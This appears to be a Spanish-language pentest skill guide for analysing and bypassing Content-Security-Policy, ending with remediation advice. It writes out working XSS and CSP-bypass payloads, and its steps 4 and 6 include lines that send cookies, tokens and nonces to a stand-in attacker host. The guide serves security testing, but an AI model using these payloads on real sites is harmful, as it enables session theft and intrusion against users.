---
name: performing-content-security-policy-bypass
description: Analizar encabezados Content-Security-Policy y eludirlos para lograr
  scripting entre sitios mediante la explotación de unsafe-inline/unsafe-eval, endpoints JSONP
  incluidos en listas permitidas, deficiencias de base-uri y form-action, y debilidades de nonces/ hashes, para después
  exfiltrar datos incluso sin controlar script-src. Utilizar durante evaluaciones de seguridad de aplicaciones web o la
  búsqueda de recompensas por errores cuando se encuentra XSS pero CSP lo bloquea, o al auditar la configuración de
  encabezados CSP en busca de debilidades.
domain: cybersecurity
subdomain: web-application-security
tags:
- csp-bypass
- content-security-policy
- xss
- script-injection
- nonce-bypass
- jsonp
- policy-misconfiguration
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---
# Elusión de Content Security Policy

## Cuándo utilizarlo
- Cuando se encuentra XSS pero la ejecución está bloqueada por Content Security Policy
- Durante evaluaciones de seguridad de aplicaciones web para evaluar la eficacia de CSP
- Al probar la solidez de CSP frente a técnicas de elusión conocidas
- Durante la búsqueda de recompensas por errores cuando CSP impide la explotación directa de XSS
- Al auditar la configuración de encabezados CSP en busca de debilidades de seguridad

## Requisitos previos
- Burp Suite para interceptar respuestas y analizar encabezados CSP
- CSP Evaluator (Google) para el análisis automatizado de políticas
- Comprensión de las directivas CSP (script-src, default-src, style-src, etc.)
- Conocimiento de técnicas de elusión de CSP (JSONP, base-uri, object-src)
- Herramientas de desarrollo del navegador para supervisar infracciones de CSP
- Colección de endpoints JSONP de dominios incluidos en listas permitidas

## Flujo de trabajo

### Paso 1 — Analizar la política CSP
```bash
# Extract CSP from response headers
curl -sI http://target.com | grep -i "content-security-policy"

# Check for CSP in meta tags
curl -s http://target.com | grep -i "content-security-policy"

# Analyze CSP with Google CSP Evaluator
# Visit: https://csp-evaluator.withgoogle.com/
# Paste the CSP policy for automated analysis

# Check for report-only mode (not enforced)
curl -sI http://target.com | grep -i "content-security-policy-report-only"
# If only report-only exists, CSP is NOT enforced - XSS works directly

# Parse directive values
# Example CSP:
# script-src 'self' 'unsafe-inline' https://cdn.example.com;
# default-src 'self'; style-src 'self' 'unsafe-inline';
# img-src *; connect-src 'self'
```


### Paso 2 — Explotar unsafe-inline y unsafe-eval
```bash
# If script-src includes 'unsafe-inline':
# CSP is effectively bypassed for inline scripts
<script>alert(document.domain)</script>
<img src=x onerror="alert(1)">

# If script-src includes 'unsafe-eval':
# eval() and related functions work
<script>eval('alert(1)')</script>
<script>setTimeout('alert(1)',0)</script>
<script>new Function('alert(1)')()</script>

# If 'unsafe-inline' with nonce:
# unsafe-inline is ignored when nonce is present (CSP3)
# Focus on nonce leaking instead
```


### Paso 3 — Explotar endpoints JSONP de dominios permitidos
```bash
# If CSP whitelists a domain with JSONP endpoints:
# script-src 'self' https://accounts.google.com

# Find JSONP endpoints on whitelisted domains
# Google:
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>

# Common JSONP endpoints:
# https://www.google.com/complete/search?client=chrome&q=test&callback=alert(1)//
# https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js

# If AngularJS is whitelisted (CDN):
# script-src includes cdnjs.cloudflare.com or ajax.googleapis.com
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>

# Exploit JSONP on whitelisted APIs
<script src="https://whitelisted-api.com/endpoint?callback=alert(1)//">
</script>
```


### Paso 4 — Explotar elusiones de base-uri y form-action
```bash
# If base-uri is not restricted:
# Inject <base> tag to redirect relative script loads
<base href="https://attacker.com/">
# All relative script src will load from attacker.com

# If form-action is not restricted:
# Steal data via form submission
<form action="https://attacker.com/steal" method="POST">
  <input name="csrf_token" value="">
</form>
<script>document.forms[0].submit()</script>

# If object-src is not restricted:
# Use Flash or plugin-based XSS
<object data="https://attacker.com/exploit.swf"></object>
<embed src="https://attacker.com/exploit.swf">
```


### Paso 5 — Explotar elusiones de nonce y hash
```bash
# Nonce leaking via CSS attribute selectors
# If attacker can inject HTML (but not script due to CSP nonce):
<style>
  script[nonce^="a"] { background: url("https://attacker.com/leak?nonce=a"); }
  script[nonce^="b"] { background: url("https://attacker.com/leak?nonce=b"); }
</style>
# Brute-force each character position to leak the nonce

# Nonce reuse detection
# If the same nonce is used across multiple pages or requests:
# Capture nonce from one page, use it to inject script on another

# DOM clobbering to override nonce checking
<form id="csp"><input name="nonce" value="attacker-controlled"></form>

# Script gadgets in whitelisted libraries
# If a whitelisted JS library has a gadget that creates scripts:
# jQuery: $.getScript(), $.globalEval()
# Lodash: _.template()
# DOMPurify bypass via prototype pollution

# Policy injection via reflected parameters
# If CSP header reflects user input:
# Inject: ;script-src 'unsafe-inline'
# Or inject: ;report-uri /csp-report;script-src-elem 'unsafe-inline'
```


### Paso 6 — Exfiltrar datos sin script-src
```bash
# Even without script execution, data exfiltration is possible:

# Via img-src (if allows external):
<img src="https://attacker.com/steal?data=SENSITIVE_DATA">

# Via CSS injection (if style-src allows unsafe-inline):
<style>
input[value^="a"] { background: url("https://attacker.com/?char=a"); }
input[value^="b"] { background: url("https://attacker.com/?char=b"); }
</style>

# Via connect-src (if allows external):
<script nonce="valid">
  fetch('https://attacker.com/steal?data=' + document.cookie);
</script>

# Via DNS prefetch:
<link rel="dns-prefetch" href="//data.attacker.com">

# Via WebRTC (if not blocked):
# WebRTC can leak data through STUN/TURN servers
```


## Conceptos clave

| Concepto | Descripción |
|---------|-------------|
| unsafe-inline | Directiva CSP que permite la ejecución de scripts insertados, anulando la protección contra XSS |
| CSP basada en nonce | Uso de nonces aleatorios para permitir scripts específicos y bloquear los inyectados |
| Elusión de JSONP | Explotación de endpoints JSONP en dominios permitidos para ejecutar callbacks controlados por el atacante |
| Inyección de política | Inyección de directivas CSP mediante entradas de usuario reflejadas en los encabezados |
| Secuestro de base-uri | Redirección de cargas de scripts relativas mediante la inyección de un elemento base |
| Gadgets de scripts | Funciones legítimas de bibliotecas que pueden abusarse para eludir CSP |
| CSP en modo de solo informe | Modo CSP no aplicado que solo registra infracciones sin bloquearlas |

## Herramientas y sistemas

| Herramienta | Propósito |
|------|---------|
| CSP Evaluator | Herramienta de Google para analizar debilidades de políticas CSP |
| Burp Suite | Proxy HTTP para analizar encabezados CSP y probar elusiones |
| CSP Scanner | Extensión del navegador para identificar oportunidades de elusión de CSP |
| csp-bypass | Lista seleccionada de técnicas y cargas útiles para eludir CSP |
| RetireJS | Identificación de bibliotecas JavaScript vulnerables en CDN permitidos |
| DOM Invader | Herramienta de Burp para probar elusiones de CSP mediante manipulación del DOM |

## Escenarios comunes

1. **XSS mediante callback JSONP** — Explotar endpoints JSONP en dominios CDN permitidos para ejecutar callbacks JavaScript que contienen cargas útiles XSS
2. **Escape del sandbox de AngularJS** — Cargar AngularJS desde un CDN permitido y usar inyección de plantillas para eludir las restricciones de scripts de CSP
3. **Filtración de nonce** — Extraer valores nonce de CSP mediante inyección CSS o manipulación del DOM para inyectar scripts con nonces válidos
4. **Secuestro de URI base** — Inyectar un elemento base para redirigir todas las cargas de scripts relativas a un servidor controlado por el atacante
5. **Explotación del modo de solo informe** — Identificar CSP en modo de solo informe, donde las infracciones se registran pero no se bloquean, permitiendo XSS directo

## Formato de salida

```
## CSP Bypass Assessment Report
- **Target**: http://target.com
- **CSP Mode**: Enforced
- **Policy**: script-src 'self' https://cdn.jsdelivr.net; default-src 'self'

### CSP Analysis
| Directive | Value | Risk |
|-----------|-------|------|
| script-src | 'self' cdn.jsdelivr.net | JSONP/Library bypass possible |
| default-src | 'self' | Moderate |
| base-uri | Not set | base-uri hijacking possible |
| object-src | Not set (falls back to default-src) | Low |

### Bypass Techniques Found
| # | Technique | Payload | Impact |
|---|-----------|---------|--------|
| 1 | AngularJS via CDN | Load angular.min.js + template injection | Full XSS |
| 2 | Missing base-uri | <base href="https://evil.com/"> | Script hijack |

### Remediation
- Remove whitelisted CDN domains; use nonce-based or hash-based CSP
- Add base-uri 'self' to prevent base element injection
- Add object-src 'none' to block plugin-based execution
- Migrate from unsafe-inline to strict nonce-based policy
- Implement strict-dynamic for modern CSP3 browsers
```

